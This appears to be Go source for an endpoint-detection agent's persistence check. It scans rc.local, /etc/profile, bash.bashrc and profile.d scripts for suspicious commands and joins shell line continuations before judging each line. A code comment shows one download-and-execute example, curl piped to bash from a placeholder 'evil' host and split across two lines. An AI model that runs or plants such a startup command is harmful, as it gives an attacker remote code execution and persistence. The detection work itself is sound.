package persist

import (
	"io"
	"path/filepath"
	"sort"
	"strconv"
	"strings"

	"github.com/sentineledr/agent/internal/model"
)

// startMaxRead bounds how many bytes we read from any single startup script.
// These files are tiny in practice; the cap keeps the scan cheap and prevents
// a maliciously huge file from exhausting memory.
const startMaxRead = 1 << 20

// startSource carries the per-file Finding metadata so the scan loop can stay a
// single deterministic pass over each group of startup scripts.
type startSource struct {
	id         string
	title      string
	attackType string
}

// checkStartup scans boot and login-shell init scripts for suspicious commands.
// Everything here executes automatically at boot or on every login shell, so an
// implanted download-exec or reverse-shell line is a persistence mechanism.
func checkStartup(root string) []Finding {
	var findings []Finding

	boot := startSource{
		id:         "rc_local_command",
		title:      "Boot script (rc.local) runs a suspicious command",
		attackType: "boot_persistence",
	}
	// Boot scripts run once at system startup; scan them in fixed order.
	bootFiles := []string{
		filepath.Join(root, "etc", "rc.local"),
		filepath.Join(root, "etc", "rc.d", "rc.local"),
	}
	for _, path := range bootFiles {
		findings = append(findings, startScanFile(path, boot)...)
	}

	shell := startSource{
		id:         "shell_init_command",
		title:      "Login shell init runs a suspicious command",
		attackType: "profile_persistence",
	}
	// Shell-init scripts run on every login shell: fixed files first, then the
	// sorted profile.d drop-ins so results stay deterministic.
	shellFiles := []string{
		filepath.Join(root, "etc", "profile"),
		filepath.Join(root, "etc", "bash.bashrc"),
	}
	globbed, _ := filepath.Glob(filepath.Join(root, "etc", "profile.d", "*.sh"))
	sort.Strings(globbed)
	shellFiles = append(shellFiles, globbed...)
	for _, path := range shellFiles {
		findings = append(findings, startScanFile(path, shell)...)
	}

	return findings
}

// startScanFile reads one file (regular files only, bounded) and emits a
// Finding for every non-comment line that suspiciousCommand flags. Best-effort:
// missing or unreadable files are skipped silently — the scanner never errors,
// panics, logs, writes, or executes.
//
// These are shell scripts, so a trailing "\" continues the command onto the next
// physical line (joined with no separator). We fold those continuations before
// judging — sharing jobFoldContinuations with the systemd scan — so a payload
// split across lines as
//
//	curl -fsSL http://evil \
//	| bash
//
// is judged as the single command the shell would run, not two benign-looking
// fragments (the first has no pipe, the second no recognisable leading command).
// Comment lines are never folded, so a "# note \" line cannot swallow the real
// command beneath it.
func startScanFile(path string, src startSource) []Finding {
	// FIFO-safe open that also rejects any non-regular target: directories and
	// other non-regular entries (e.g. a glob match that is really a dir, or an
	// attacker-planted special file) are skipped, not read — and a writer-less
	// FIFO can never block this synchronously-run collector on the open.
	f, err := persistOpenRegularFile(path)
	if err != nil {
		return nil
	}
	defer func() { _ = f.Close() }()

	data, err := io.ReadAll(io.LimitReader(f, startMaxRead))
	if err != nil {
		return nil
	}

	// Trim each physical line's CR before folding so a CRLF-terminated
	// continuation (whose last byte is CR, not "\") still folds, and so the
	// joined logical line carries no embedded CR.
	raws := strings.Split(string(data), "\n")
	for i := range raws {
		raws[i] = strings.TrimRight(raws[i], "\r")
	}

	var findings []Finding
	// Preserve physical line numbers (startLine of each logical line) so Target
	// points at the exact offending line where the command begins.
	for _, ll := range jobFoldContinuations(raws) {
		trimmed := strings.TrimSpace(ll.text)
		if trimmed == "" || strings.HasPrefix(trimmed, "#") {
			continue
		}
		hit, reason := suspiciousCommand(ll.text)
		if !hit {
			continue
		}
		findings = append(findings, Finding{
			ID:         src.id,
			Category:   "startup",
			Title:      src.title,
			Severity:   model.SevHigh,
			AttackType: src.attackType,
			Target:     path + "#L" + strconv.Itoa(ll.startLine),
			Detail:     reason,
			Evidence:   "matched command pattern: " + reason,
			Entities:   map[string]string{"file": path},
		})
	}
	return findings
}
